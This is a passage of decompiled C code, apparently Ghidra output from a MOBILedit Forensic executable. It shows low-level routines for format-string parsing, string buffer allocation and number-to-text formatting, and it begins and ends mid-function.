      FUN_14043e170("Unknown format specifier.");
    }
  }
LAB_1404295cf:
  return pbVar4 + 1;
}


/* [VA: 0x140429640 | MOBILeditForensic.exe.c:685074] */
char * FUN_140429640(char *param_1,char *param_2,undefined8 *param_3)

{
  char cVar1;
  ulonglong uVar2;
  undefined4 uVar3;
  uint uVar4;
  undefined8 *puVar5;
  char *pcVar6;
  undefined8 local_48;
  undefined8 uStack_40;
  undefined8 local_38;
  undefined8 local_28;
  undefined8 uStack_20;
  undefined8 local_18;
  
  if ((byte)(*param_1 - 0x31U) < 9) {
    uVar4 = 0;
    do {
      if (0xccccccc < uVar4) goto LAB_1404297fc;
      cVar1 = *param_1;
      param_1 = param_1 + 1;
      uVar4 = (int)cVar1 + (uVar4 * 5 + -0x18) * 2;
    } while (((param_1 != param_2) && ('/' < *param_1)) && (*param_1 < ':'));
    if (uVar4 < 0x80000000) {
      *(uint *)*param_3 = uVar4;
      return param_1;
    }
LAB_1404297fc:
                    // WARNING: Subroutine does not return
    FUN_14043e170("Number is too big");
  }
  if (*param_1 != '{') {
    return param_1;
  }
  pcVar6 = param_1 + 1;
  if (pcVar6 == param_2) goto LAB_1404297e2;
  cVar1 = *pcVar6;
  if ((cVar1 == '}') || (cVar1 == ':')) {
    uVar2 = *(ulonglong *)(param_3[1] + 0x18);
    if ((longlong)uVar2 < 0) {
                    // WARNING: Subroutine does not return
      FUN_14043e170("Can not switch from manual to automatic indexing");
    }
    *(ulonglong *)(param_3[1] + 0x18) = uVar2 + 1;
    FUN_140426600((char *)&local_28,param_3[2],uVar2);
    puVar5 = &local_48;
  }
  else {
    if (9 < (byte)(cVar1 - 0x30U)) goto LAB_1404297e2;
    uVar4 = 0;
    if (cVar1 == '0') {
      pcVar6 = param_1 + 2;
    }
    else {
      do {
        if (0xccccccc < uVar4) goto LAB_1404297fc;
        cVar1 = *pcVar6;
        pcVar6 = pcVar6 + 1;
        uVar4 = (int)cVar1 + (uVar4 * 5 + -0x18) * 2;
      } while (((pcVar6 != param_2) && ('/' < *pcVar6)) && (*pcVar6 < ':'));
      if (0x7fffffff < uVar4) goto LAB_1404297fc;
    }
    if ((pcVar6 == param_2) || ((*pcVar6 != '}' && (*pcVar6 != ':')))) goto LAB_1404297e2;
    if (0 < *(longlong *)(param_3[1] + 0x18)) {
                    // WARNING: Subroutine does not return
      FUN_14043e170("Can not switch from automatic to manual indexing");
    }
    *(undefined8 *)(param_3[1] + 0x18) = 0xffffffffffffffff;
    FUN_140426600((char *)&local_48,param_3[2],(ulonglong)uVar4);
    puVar5 = &local_28;
    local_28 = local_48;
    uStack_20 = uStack_40;
    local_18 = local_38;
  }
  local_48 = local_28;
  uStack_40 = uStack_20;
  local_38 = local_18;
  uVar3 = FUN_140426960(puVar5);
  *(undefined4 *)*param_3 = uVar3;
  if (*pcVar6 == '}') {
    return pcVar6 + 1;
  }
LAB_1404297e2:
                    // WARNING: Subroutine does not return
  FUN_14043e170("Invalid format string.");
}


/* [VA: 0x140429890 | MOBILeditForensic.exe.c:685164] */
longlong * FUN_140429890(longlong *param_1,ulonglong param_2,undefined8 param_3,void *param_4)

{
  undefined1 *puVar1;
  ulonglong uVar2;
  ulonglong uVar3;
  void *pvVar4;
  undefined1 *puVar5;
  longlong lVar6;
  void *pvVar7;
  ulonglong uVar8;
  ulonglong uVar9;
  void *_Dst;
  
  uVar9 = 0x7fffffffffffffff;
  if (0x7fffffffffffffff < param_2) {
                    // WARNING: Subroutine does not return
    FUN_1400e7ad0();
  }
  uVar8 = param_2 | 0xf;
  uVar3 = param_1[3];
  if ((uVar8 < 0x8000000000000000) && (uVar3 <= 0x7fffffffffffffff - (uVar3 >> 1))) {
    uVar2 = (uVar3 >> 1) + uVar3;
    uVar9 = uVar8;
    if (uVar8 < uVar2) {
      uVar9 = uVar2;
    }
    puVar1 = (undefined1 *)(uVar9 + 1);
    if (puVar1 == (undefined1 *)0x0) {
      _Dst = (void *)0x0;
    }
    else {
      if ((undefined1 *)0xfff < puVar1) {
        puVar5 = (undefined1 *)(uVar9 + 0x28);
        if (puVar5 <= puVar1) {
                    // WARNING: Subroutine does not return
          FUN_1400eab20();
        }
        goto LAB_140429922;
      }
      _Dst = (void *)FUN_140e361a4((size_t)puVar1);
    }
  }
  else {
    puVar5 = &DAT_8000000000000027;
LAB_140429922:
    lVar6 = FUN_140e361a4((size_t)puVar5);
    if (lVar6 == 0) goto LAB_1404299b4;
    _Dst = (void *)(lVar6 + 0x27U & 0xffffffffffffffe0);
    *(longlong *)((longlong)_Dst - 8) = lVar6;
  }
  param_1[2] = param_2;
  param_1[3] = uVar9;
  memcpy(_Dst,param_4,param_2);
  *(undefined1 *)((longlong)_Dst + param_2) = 0;
  if (0xf < uVar3) {
    pvVar4 = (void *)*param_1;
    pvVar7 = pvVar4;
    if ((0xfff < uVar3 + 1) &&
       (pvVar7 = *(void **)((longlong)pvVar4 + -8),
       0x1f < (ulonglong)((longlong)pvVar4 + (-8 - (longlong)pvVar7)))) {
LAB_1404299b4:
                    // WARNING: Subroutine does not return
      _invalid_parameter_noinfo_noreturn();
    }
    thunk_FUN_140e3676c(pvVar7);
  }
  *param_1 = (longlong)_Dst;
  return param_1;
}


/* [VA: 0x1404299d0 | MOBILeditForensic.exe.c:685237] */
undefined8 FUN_1404299d0(undefined8 param_1)

{
  return param_1;
}


/* [VA: 0x140429c20 | MOBILeditForensic.exe.c:685245] */
void FUN_140429c20(longlong param_1,longlong param_2,undefined8 *param_3)

{
  ulonglong *puVar1;
  undefined8 *puVar2;
  undefined8 uVar3;
  undefined8 *puVar4;
  ulonglong uVar5;
  
  puVar4 = param_3;
  if (0xf < (ulonglong)param_3[3]) {
    puVar4 = (undefined8 *)*param_3;
  }
  uVar3 = param_3[2];
  uVar5 = *(ulonglong *)(param_1 + param_2 * 8) & 0xfffffffffffffff;
  puVar2 = (undefined8 *)(uVar5 + 0x18 + param_1);
  *puVar2 = puVar4;
  puVar2[1] = uVar3;
  puVar1 = (ulonglong *)(param_1 + param_2 * 8);
  *puVar1 = *puVar1 & 0xfffffffffffffff;
  puVar1 = (ulonglong *)(param_1 + param_2 * 8);
  *puVar1 = *puVar1 | 0xc000000000000000;
  if (param_2 + 1U < 3) {
    *(ulonglong *)(param_1 + 8 + param_2 * 8) = uVar5 + 0x10 & 0xfffffffffffffff;
  }
  return;
}


/* [VA: 0x140429ce0 | MOBILeditForensic.exe.c:685275] */
void FUN_140429ce0(longlong param_1,longlong param_2,byte param_3,undefined4 *param_4)

{
  ulonglong *puVar1;
  ulonglong uVar2;
  
  puVar1 = (ulonglong *)(param_1 + param_2 * 8);
  uVar2 = *(ulonglong *)(param_1 + param_2 * 8) & 0xfffffffffffffff;
  *(undefined4 *)(uVar2 + 0x18 + param_1) = *param_4;
  *puVar1 = (ulonglong)param_3 << 0x3c | *puVar1 & 0xfffffffffffffff;
  if (param_2 + 1U < 3) {
    puVar1[1] = uVar2 + 4 & 0xfffffffffffffff;
  }
  return;
}


/* [VA: 0x140429d40 | MOBILeditForensic.exe.c:685293] */
void FUN_140429d40(longlong param_1,longlong param_2,byte param_3,undefined8 *param_4)

{
  ulonglong *puVar1;
  undefined8 *puVar2;
  undefined8 uVar3;
  ulonglong uVar4;
  
  puVar1 = (ulonglong *)(param_1 + param_2 * 8);
  uVar3 = param_4[1];
  uVar4 = *(ulonglong *)(param_1 + param_2 * 8) & 0xfffffffffffffff;
  puVar2 = (undefined8 *)(uVar4 + 0x18 + param_1);
  *puVar2 = *param_4;
  puVar2[1] = uVar3;
  *puVar1 = (ulonglong)param_3 << 0x3c | *puVar1 & 0xfffffffffffffff;
  if (param_2 + 1U < 3) {
    puVar1[1] = uVar4 + 0x10 & 0xfffffffffffffff;
  }
  return;
}


/* [VA: 0x140429da0 | MOBILeditForensic.exe.c:685316] */
void FUN_140429da0(longlong param_1,longlong param_2,byte param_3,undefined8 *param_4)

{
  ulonglong *puVar1;
  ulonglong uVar2;
  
  puVar1 = (ulonglong *)(param_1 + param_2 * 8);
  uVar2 = *(ulonglong *)(param_1 + param_2 * 8) & 0xfffffffffffffff;
  *(undefined8 *)(uVar2 + 0x18 + param_1) = *param_4;
  *puVar1 = (ulonglong)param_3 << 0x3c | *puVar1 & 0xfffffffffffffff;
  if (param_2 + 1U < 3) {
    puVar1[1] = uVar2 + 8 & 0xfffffffffffffff;
  }
  return;
}


/* [VA: 0x140429e00 | MOBILeditForensic.exe.c:685334] */
void FUN_140429e00(longlong param_1,longlong param_2,byte param_3,undefined8 *param_4)

{
  ulonglong *puVar1;
  ulonglong uVar2;
  
  puVar1 = (ulonglong *)(param_1 + param_2 * 8);
  uVar2 = *(ulonglong *)(param_1 + param_2 * 8) & 0xfffffffffffffff;
  *(undefined8 *)(uVar2 + 8 + param_1) = *param_4;
  *puVar1 = (ulonglong)param_3 << 0x3c | *puVar1 & 0xfffffffffffffff;
  if (param_2 == -1) {
    puVar1[1] = uVar2 + 8 & 0xfffffffffffffff;
  }
  return;
}


/* [VA: 0x140429f40 | MOBILeditForensic.exe.c:685352] */
uint FUN_140429f40(void *param_1,ulonglong param_2,void *param_3,ulonglong param_4)

{
  uint uVar1;
  ulonglong _Size;
  
  _Size = param_2;
  if (param_4 < param_2) {
    _Size = param_4;
  }
  uVar1 = memcmp(param_1,param_3,_Size);
  if (uVar1 == 0) {
    if (param_2 < param_4) {
      return 0xffffffff;
    }
    uVar1 = (uint)(param_4 < param_2);
  }
  return uVar1;
}


/* [VA: 0x140429fa0 | MOBILeditForensic.exe.c:685374] */
longlong * FUN_140429fa0(longlong *param_1,longlong *param_2,uint *param_3)

{
  longlong lVar1;
  undefined4 uVar2;
  longlong *plVar3;
  bool bVar4;
  longlong *local_48;
  longlong *plStack_40;
  longlong *local_38;
  undefined8 uStack_30;
  longlong local_28;
  
  FUN_140421e60(param_1,(longlong *)&local_38,param_3);
  if (*(char *)(local_28 + 0x19) == '\0') {
    bVar4 = *param_3 < *(uint *)(local_28 + 0x20);
    if (*param_3 == *(uint *)(local_28 + 0x20)) {
      if (*(longlong *)(param_3 + 2) == *(longlong *)(local_28 + 0x28)) {
        uVar2 = FUN_14041eed0((undefined8 *)(param_3 + 4),(undefined8 *)(local_28 + 0x30));
        bVar4 = (bool)((byte)uVar2 >> 7);
      }
      else {
        bVar4 = *(longlong *)(param_3 + 2) < *(longlong *)(local_28 + 0x28);
      }
    }
    if (bVar4 == false) {
      *param_2 = local_28;
      *(undefined1 *)(param_2 + 1) = 0;
      return param_2;
    }
  }
  if (param_1[1] != 0x276276276276276) {
    lVar1 = *param_1;
    plStack_40 = (longlong *)0x0;
    local_48 = param_1;
    plVar3 = (longlong *)FUN_140e361a4(0x68);
    *(uint *)(plVar3 + 4) = *param_3;
    plVar3[5] = *(longlong *)(param_3 + 2);
    plStack_40 = plVar3;
    FUN_140293c50(plVar3 + 6,(undefined8 *)(param_3 + 4));
    plVar3[10] = 0;
    plVar3[0xb] = 0;
    plVar3[0xc] = 0;
    *plVar3 = lVar1;
    plVar3[1] = lVar1;
    plVar3[2] = lVar1;
    *(undefined2 *)(plVar3 + 3) = 0;
    local_48 = local_38;
    plStack_40 = (longlong *)uStack_30;
    plVar3 = FUN_14043ce10(param_1,(longlong *)&local_48,plVar3);
    *param_2 = (longlong)plVar3;
    *(undefined1 *)(param_2 + 1) = 1;
    return param_2;
  }
                    // WARNING: Subroutine does not return
  FUN_14010ca90();
}


/* [VA: 0x14042a1a0 | MOBILeditForensic.exe.c:685434] */
longlong FUN_14042a1a0(void *param_1,longlong param_2,void *param_3)

{
  memmove(param_3,param_1,param_2 - (longlong)param_1);
  return (param_2 - (longlong)param_1) + (longlong)param_3;
}


/* [VA: 0x14042a1d0 | MOBILeditForensic.exe.c:685443] */
undefined4 *
FUN_14042a1d0(undefined1 *param_1,undefined1 *param_2,undefined4 *param_3,undefined8 param_4)

{
  longlong *plVar1;
  undefined1 *puVar2;
  longlong lVar3;
  undefined1 *puVar4;
  undefined4 *puVar5;
  
  if (param_1 != param_2) {
    puVar4 = param_1 + 0x28;
    puVar5 = param_3;
    do {
      *param_3 = *(undefined4 *)(puVar4 + -0x28);
      FUN_140293c50((undefined8 *)(param_3 + 2),(undefined8 *)(puVar4 + -0x20));
      *(undefined1 *)(param_3 + 10) = *puVar4;
      plVar1 = (longlong *)(param_3 + 0xc);
      *plVar1 = 0;
      *(undefined8 *)(param_3 + 0xe) = 0;
      lVar3 = FUN_140e361a4(0x58);
      *(longlong *)lVar3 = lVar3;
      *(longlong *)(lVar3 + 8) = lVar3;
      *(longlong *)(lVar3 + 0x10) = lVar3;
      *(undefined2 *)(lVar3 + 0x18) = 0x101;
      *plVar1 = lVar3;
      FUN_140420320(plVar1,(longlong *)(puVar4 + 8),puVar5,param_4);
      FUN_140293c50((undefined8 *)(param_3 + 0x10),(undefined8 *)(puVar4 + 0x18));
      param_3 = param_3 + 0x18;
      puVar2 = puVar4 + 0x38;
      puVar4 = puVar4 + 0x60;
    } while (puVar2 != param_2);
  }
  return param_3;
}


/* [VA: 0x14042a2c0 | MOBILeditForensic.exe.c:685481] */
undefined4 * FUN_14042a2c0(undefined4 *param_1,undefined4 *param_2,undefined4 *param_3)

{
  for (; param_1 != param_2; param_1 = param_1 + 10) {
    *param_3 = *param_1;
    FUN_140293c50((undefined8 *)(param_3 + 2),(undefined8 *)(param_1 + 2));
    param_3 = param_3 + 10;
  }
  return param_3;
}


/* [VA: 0x14042a330 | MOBILeditForensic.exe.c:685494] */
undefined4 * FUN_14042a330(undefined4 *param_1,undefined4 *param_2,undefined4 *param_3)

{
  for (; param_1 != param_2; param_1 = param_1 + 0xc) {
    *param_3 = *param_1;
    *(undefined8 *)(param_3 + 2) = *(undefined8 *)(param_1 + 2);
    FUN_140293c50((undefined8 *)(param_3 + 4),(undefined8 *)(param_1 + 4));
    param_3 = param_3 + 0xc;
  }
  return param_3;
}


/* [VA: 0x14042a3a0 | MOBILeditForensic.exe.c:685508] */
longlong * FUN_14042a3a0(longlong *param_1,longlong *param_2,longlong *param_3,undefined8 param_4)

{
  longlong lVar1;
  longlong *plVar2;
  
  plVar2 = param_3;
  for (; param_1 != param_2; param_1 = param_1 + 2) {
    *param_3 = 0;
    param_3[1] = 0;
    lVar1 = FUN_140e361a4(0x58);
    *(longlong *)lVar1 = lVar1;
    *(longlong *)(lVar1 + 8) = lVar1;
    *(longlong *)(lVar1 + 0x10) = lVar1;
    *(undefined2 *)(lVar1 + 0x18) = 0x101;
    *param_3 = lVar1;
    FUN_140420320(param_3,param_1,plVar2,param_4);
    param_3 = param_3 + 2;
  }
  return param_3;
}


/* [VA: 0x14042a440 | MOBILeditForensic.exe.c:685532] */
undefined4 * FUN_14042a440(longlong param_1,longlong param_2,undefined4 *param_3,undefined8 param_4)

{
  longlong *plVar1;
  longlong lVar2;
  undefined1 *puVar3;
  undefined4 *puVar4;
  
  if (param_2 != 0) {
    puVar3 = (undefined1 *)(param_1 + 0x28);
    puVar4 = param_3;
    do {
      *param_3 = *(undefined4 *)(puVar3 + -0x28);
      FUN_140293c50((undefined8 *)(param_3 + 2),(undefined8 *)(puVar3 + -0x20));
      *(undefined1 *)(param_3 + 10) = *puVar3;
      plVar1 = (longlong *)(param_3 + 0xc);
      *plVar1 = 0;
      *(undefined8 *)(param_3 + 0xe) = 0;
      lVar2 = FUN_140e361a4(0x58);
      *(longlong *)lVar2 = lVar2;
      *(longlong *)(lVar2 + 8) = lVar2;
      *(longlong *)(lVar2 + 0x10) = lVar2;
      *(undefined2 *)(lVar2 + 0x18) = 0x101;
      *plVar1 = lVar2;
      FUN_140420320(plVar1,(longlong *)(puVar3 + 8),puVar4,param_4);
      FUN_140293c50((undefined8 *)(param_3 + 0x10),(undefined8 *)(puVar3 + 0x18));
      param_3 = param_3 + 0x18;
      puVar3 = puVar3 + 0x60;
      param_2 = param_2 + -1;
    } while (param_2 != 0);
  }
  return param_3;
}


/* [VA: 0x14042a520 | MOBILeditForensic.exe.c:685568] */
undefined4 *
FUN_14042a520(undefined4 *param_1,undefined4 *param_2,undefined4 *param_3,undefined8 param_4)

{
  for (; param_1 != param_2; param_1 = param_1 + 0x18) {
    FUN_14042fef0(param_4,param_3,param_1);
    param_3 = param_3 + 0x18;
  }
  return param_3;
}


/* [VA: 0x14042a790 | MOBILeditForensic.exe.c:685581] */
void FUN_14042a790(longlong param_1)

{
                    // WARNING: Could not recover jumptable at 0x00014042a7aa. Too many branches
                    // WARNING: Treating indirect jump as call
  (*(code *)(switchD_1412cd9d7::caseD_b.e_magic + *(uint *)(&DAT_14042a84c + param_1 * 4)))();
  return;
}


/* [VA: 0x14042a860 | MOBILeditForensic.exe.c:685592] */
void FUN_14042a860(longlong param_1)

{
                    // WARNING: Could not recover jumptable at 0x00014042a87b. Too many branches
                    // WARNING: Treating indirect jump as call
  (*(code *)(switchD_1412cd9d7::caseD_b.e_magic + *(uint *)(&LAB_14042a8e8 + param_1 * 4)))();
  return;
}



// WARNING: Function: __security_check_cookie replaced with injection: security_check_cookie


/* [VA: 0x14042a900 | MOBILeditForensic.exe.c:685605] */
longlong * FUN_14042a900(undefined1 *param_1,longlong *param_2,longlong *param_3)

{
  code *pcVar1;
  uint uVar2;
  longlong *plVar3;
  ulonglong uVar4;
  byte *pbVar5;
  ulonglong *_Src;
  undefined8 *puVar6;
  size_t _Size;
  int *piVar7;
  undefined1 auStackY_148 [32];
  byte local_118 [8];
  undefined2 local_110 [4];
  byte *local_108;
  undefined8 uStack_100;
  undefined4 local_f8;
  int local_e8 [2];
  undefined2 *local_e0;
  byte *local_d8;
  int *local_d0;
  int *local_c8;
  byte *local_c0;
  byte **local_b8;
  undefined1 local_a8;
  undefined1 uStack_a7;
  undefined1 uStack_a6;
  undefined1 uStack_a5;
  undefined1 uStack_a4;
  undefined1 uStack_a3;
  undefined1 uStack_a2;
  undefined1 uStack_a1;
  char cStack_a0;
  undefined1 uStack_9f;
  undefined1 uStack_9e;
  undefined1 uStack_9d;
  undefined1 uStack_9c;
  undefined1 uStack_9b;
  undefined1 uStack_9a;
  undefined1 uStack_99;
  undefined4 local_98;
  byte local_88 [16];
  byte local_78 [63];
  undefined1 local_39;
  ulonglong local_38 [2];
  
  local_38[0] = DAT_143526600 ^ (ulonglong)auStackY_148;
  switch(*param_1) {
  case 0:
    *param_2 = *(longlong *)*param_3;
    break;
  case 1:
    FUN_14041da00(param_3,param_2,*(uint *)(param_1 + 8));
    break;
  case 2:
    puVar6 = (undefined8 *)param_3[1];
    local_108 = (byte *)*puVar6;
    uStack_100 = puVar6[1];
    local_f8 = *(undefined4 *)(puVar6 + 2);
    FUN_14042d260(param_2,*(undefined8 **)*param_3,*(uint *)(param_1 + 8),(int *)&local_108,
                  ((undefined8 *)*param_3)[3]);
    break;
  case 3:
    puVar6 = (undefined8 *)param_3[1];
    local_108 = (byte *)*puVar6;
    uStack_100 = puVar6[1];
    local_f8 = *(undefined4 *)(puVar6 + 2);
    FUN_14042d700(param_2,*(undefined8 **)*param_3,*(ulonglong *)(param_1 + 8),(int *)&local_108,
                  ((undefined8 *)*param_3)[3]);
    break;
  case 4:
    puVar6 = (undefined8 *)param_3[1];
    local_108 = (byte *)*puVar6;
    uStack_100 = puVar6[1];
    local_f8 = *(undefined4 *)(puVar6 + 2);
    FUN_14042dbc0(param_2,*(undefined8 **)*param_3,*(ulonglong *)(param_1 + 8),(int *)&local_108,
                  ((undefined8 *)*param_3)[3]);
    break;
  case 5:
    puVar6 = (undefined8 *)param_3[1];
    local_108 = (byte *)*puVar6;
    uStack_100 = puVar6[1];
    local_f8 = *(undefined4 *)(puVar6 + 2);
    FUN_140424240(param_2,*(undefined8 **)*param_3,param_1[8],(int *)&local_108,
                  ((undefined8 *)*param_3)[3]);
    break;
  case 6:
    puVar6 = (undefined8 *)param_3[1];
    local_118[0] = param_1[8];
    local_a8 = *(undefined1 *)puVar6;
    uStack_a7 = *(undefined1 *)((longlong)puVar6 + 1);
    uStack_a6 = *(undefined1 *)((longlong)puVar6 + 2);
    uStack_a5 = *(undefined1 *)((longlong)puVar6 + 3);
    uStack_a4 = *(undefined1 *)((longlong)puVar6 + 4);
    uStack_a3 = *(undefined1 *)((longlong)puVar6 + 5);
    uStack_a2 = *(undefined1 *)((longlong)puVar6 + 6);
    uStack_a1 = *(undefined1 *)((longlong)puVar6 + 7);
    local_108 = (byte *)*puVar6;
    cStack_a0 = *(char *)(puVar6 + 1);
    uStack_9f = *(undefined1 *)((longlong)puVar6 + 9);
    uStack_9e = *(undefined1 *)((longlong)puVar6 + 10);
    uStack_9d = *(undefined1 *)((longlong)puVar6 + 0xb);
    uStack_9c = *(undefined1 *)((longlong)puVar6 + 0xc);
    uStack_9b = *(undefined1 *)((longlong)puVar6 + 0xd);
    uStack_9a = *(undefined1 *)((longlong)puVar6 + 0xe);
    uStack_99 = *(undefined1 *)((longlong)puVar6 + 0xf);
    uStack_100 = puVar6[1];
    local_f8 = *(undefined4 *)(puVar6 + 2);
    puVar6 = *(undefined8 **)*param_3;
    local_98 = local_f8;
    if ((cStack_a0 != '\0') && (cStack_a0 != 'c')) {
      FUN_14042c900(param_2,puVar6,local_118[0],(int *)&local_108,((undefined8 *)*param_3)[3]);
      return param_2;
    }
    local_108 = local_118;
    piVar7 = (int *)&local_a8;
    uStack_100 = 1;
    goto LAB_14042aacd;
  case 7:
    FUN_140424890(param_2,*(undefined8 **)*param_3,*(float *)(param_1 + 8),(int *)param_3[1],
                  ((undefined8 *)*param_3)[3]);
    break;
  case 8:
    FUN_1404252b0(param_2,*(undefined8 **)*param_3,*(double *)(param_1 + 8),(int *)param_3[1],
                  ((undefined8 *)*param_3)[3]);
    break;
  case 9:
    FUN_140425ad0(param_2,*(undefined8 **)*param_3,*(double *)(param_1 + 8),(int *)param_3[1],
                  ((undefined8 *)*param_3)[3]);
    break;
  case 10:
    uVar4 = *(ulonglong *)(param_1 + 8);
    _Src = local_38;
    local_c8 = (int *)param_3[1];
    puVar6 = *(undefined8 **)*param_3;
    do {
      _Src = (ulonglong *)((longlong)_Src + -1);
      uVar2 = (uint)uVar4;
      uVar4 = uVar4 >> 4;
      *(char *)_Src = "0123456789abcdefghijklmnopqrstuvwxyz"[uVar2 & 0xf];
    } while (uVar4 != 0);
    _Size = (longlong)local_38 - (longlong)_Src;
    if ((longlong)_Size < 0x11) {
      memcpy(local_88,_Src,_Size);
      uStack_100 = (ulonglong)uStack_100._4_4_ << 0x20;
      local_108 = local_88 + _Size;
    }
    else {
      local_108 = local_78;
      uStack_100 = CONCAT44(uStack_100._4_4_,0x84);
    }
    local_e8[0] = ((int)local_108 - (int)local_88) + 2;
    local_110[0] = 0x7830;
    if ((char)local_c8[2] == 'P') {
      local_110[0] = 0x5830;
      for (pbVar5 = local_88; pbVar5 != local_108; pbVar5 = pbVar5 + 1) {
        if ((byte)(*pbVar5 + 0x9f) < 0x1a) {
          *pbVar5 = *pbVar5 - 0x20;
        }
      }
    }
    if ((*(char *)((longlong)local_c8 + 0xd) == '\0') || (*(char *)((longlong)local_c8 + 9) != '\0')
       ) {
      local_e0 = local_110;
      local_118[0] = 0;
      local_d8 = local_118;
      local_d0 = local_e8;
      local_c0 = local_88;
      local_b8 = &local_108;
      FUN_14042ba50(param_2,puVar6,local_e8[0],local_c8,'\x02',&local_e0);
    }
    else {
      local_e0 = local_110;
      local_118[0] = 1;
      local_d8 = local_118;
      local_d0 = local_e8;
      local_c0 = local_88;
      local_b8 = &local_108;
      FUN_140438130(&local_e0,param_2,puVar6);
    }
    break;
  case 0xb:
    puVar6 = (undefined8 *)*param_3;
    uStack_100 = -1;
    local_108 = *(byte **)(param_1 + 8);
    do {
      uStack_100 = uStack_100 + 1;
    } while (local_108[uStack_100] != 0);
    goto LAB_14042ad3d;
  case 0xc:
    puVar6 = (undefined8 *)*param_3;
    local_108 = *(byte **)(param_1 + 8);
    uStack_100 = *(longlong *)(param_1 + 0x10);
LAB_14042ad3d:
    piVar7 = (int *)param_3[1];
    puVar6 = (undefined8 *)*puVar6;
LAB_14042aacd:
    FUN_140423f80(param_2,puVar6,(longlong *)&local_108,piVar7);
    break;
  case 0xd:
    local_108 = *(byte **)(param_1 + 8);
    uStack_100 = *(longlong *)(param_1 + 0x10);
    FUN_140439d80();
    pcVar1 = (code *)swi(3);
    plVar3 = (longlong *)(*pcVar1)();
    return plVar3;
  default:
                    // WARNING: Subroutine does not return
    _invalid_parameter_noinfo_noreturn();
  }
  return param_2;
}



// WARNING: Function: __security_check_cookie replaced with injection: security_check_cookie


/* [VA: 0x14042adc0 | MOBILeditForensic.exe.c:685823] */
longlong * FUN_14042adc0(undefined1 *param_1,longlong *param_2,longlong *param_3)

{
  float fVar1;
  char cVar2;
  undefined1 uVar3;
  int iVar4;
  uint uVar5;
  longlong *plVar6;
  ulonglong uVar7;
  ulonglong uVar8;
  ulonglong *_Src;
  longlong lVar9;
  undefined8 *puVar10;
  char *_Size;
  char *pcVar11;
  size_t _Size_00;
  char *pcVar12;
  undefined1 *puVar13;
  undefined1 *puVar14;
  char acStack_288 [88];
  undefined *puStack_230;
  undefined1 auStack_228 [32];
  undefined4 local_208;
  undefined4 local_200;
  char *local_1f8;
  undefined4 local_1f0;
  undefined4 uStack_1ec;
  undefined4 uStack_1e8;
  undefined4 uStack_1e4;
  longlong local_1e0;
  char local_1d8 [24];
  char local_1c0 [24];
  char local_1a8 [24];
  char local_190 [24];
  char local_178 [24];
  char local_160 [24];
  char local_148 [24];
  char local_130 [31];
  char local_111 [72];
  char local_c9 [64];
  char local_89 [64];
  undefined1 local_49;
  ulonglong local_48 [4];
  
  local_48[0] = DAT_143526600 ^ (ulonglong)auStack_228;
  switch(*param_1) {
  case 0:
    *param_2 = *param_3;
    return param_2;
  case 1:
    puStack_230 = (undefined *)0x14042ae34;
    FUN_14041da50(param_3,param_2,*(uint *)(param_1 + 8));
    return param_2;
  case 2:
    puVar10 = (undefined8 *)*param_3;
    pcVar11 = local_111 + 1;
    uVar5 = *(uint *)(param_1 + 8);
    do {
      pcVar11 = pcVar11 + -1;
      *pcVar11 = (char)uVar5 + (char)((ulonglong)uVar5 / 10) * -10 + '0';
      uVar5 = (uint)((ulonglong)uVar5 / 10);
    } while (uVar5 != 0);
    pcVar12 = local_111 + (1 - (longlong)pcVar11);
    if ((longlong)pcVar12 < 0x19) {
      puStack_230 = (undefined *)0x14042aea0;
      memcpy(local_178,pcVar11,(size_t)pcVar12);
      pcVar12 = local_178 + (longlong)pcVar12;
      pcVar11 = local_178;
      if (local_178 == pcVar12) break;
    }
    else {
      pcVar12 = local_160;
      pcVar11 = local_178;
    }
    do {
      cVar2 = *pcVar11;
      if ((ulonglong)puVar10[3] < puVar10[2] + 1) {
        puStack_230 = (undefined *)0x14042aed9;
        (**(code **)*puVar10)(puVar10);
      }
      pcVar11 = pcVar11 + 1;
      *(char *)(puVar10[2] + puVar10[1]) = cVar2;
      puVar10[2] = puVar10[2] + 1;
    } while (pcVar11 != pcVar12);
    break;
  case 3:
    uVar7 = *(ulonglong *)(param_1 + 8);
    puVar10 = (undefined8 *)*param_3;
    pcVar11 = local_1d8;
    if ((longlong)uVar7 < 0) {
      local_1d8[0] = '-';
      uVar7 = -uVar7;
      pcVar11 = local_1d8 + 1;
    }
    pcVar12 = local_c9 + 1;
    do {
      pcVar12 = pcVar12 + -1;
      uVar8 = uVar7 / 10;
      *pcVar12 = (char)uVar7 + (char)uVar8 * -10 + '0';
      uVar7 = uVar8;
    } while (uVar8 != 0);
    _Size = local_c9 + (1 - (longlong)pcVar12);
    if ((longlong)(local_1c0 + -(longlong)pcVar11) < (longlong)_Size) {
      pcVar11 = local_1c0;
      pcVar12 = local_1d8;
    }
    else {
      puStack_230 = (undefined *)0x14042afb8;
      memcpy(pcVar11,pcVar12,(size_t)_Size);
      pcVar11 = pcVar11 + (longlong)_Size;
      pcVar12 = local_1d8;
      if (local_1d8 == pcVar11) break;
    }
    do {
      cVar2 = *pcVar12;
      if ((ulonglong)puVar10[3] < puVar10[2] + 1) {
        puStack_230 = (undefined *)0x14042afe9;
        (**(code **)*puVar10)(puVar10);
      }
      pcVar12 = pcVar12 + 1;
      *(char *)(puVar10[2] + puVar10[1]) = cVar2;
      puVar10[2] = puVar10[2] + 1;
    } while (pcVar12 != pcVar11);
    break;
  case 4:
    puVar10 = (undefined8 *)*param_3;
    pcVar11 = local_89 + 1;
    uVar7 = *(ulonglong *)(param_1 + 8);
    do {
      pcVar11 = pcVar11 + -1;
      uVar8 = uVar7 / 10;
      *pcVar11 = (char)uVar7 + (char)uVar8 * -10 + '0';
      uVar7 = uVar8;
    } while (uVar8 != 0);
    pcVar12 = local_89 + (1 - (longlong)pcVar11);
    if ((longlong)pcVar12 < 0x19) {
      puStack_230 = (undefined *)0x14042b073;
      memcpy(local_160,pcVar11,(size_t)pcVar12);
      pcVar12 = local_160 + (longlong)pcVar12;
      pcVar11 = local_160;
      if (local_160 == pcVar12) break;
    }
    else {
      pcVar12 = local_148;
      pcVar11 = local_160;
    }
    do {
      cVar2 = *pcVar11;
      if ((ulonglong)puVar10[3] < puVar10[2] + 1) {
        puStack_230 = (undefined *)0x14042b0a9;
        (**(code **)*puVar10)(puVar10);
      }
      pcVar11 = pcVar11 + 1;
      *(char *)(puVar10[2] + puVar10[1]) = cVar2;
      puVar10[2] = puVar10[2] + 1;
    } while (pcVar11 != pcVar12);
    break;
  case 5:
    puVar10 = (undefined8 *)*param_3;
    pcVar11 = "false";
    if (param_1[8] != '\0') {
      pcVar11 = "true";
    }
    cVar2 = *pcVar11;
    while (cVar2 != '\0') {
      cVar2 = *pcVar11;
      pcVar11 = pcVar11 + 1;
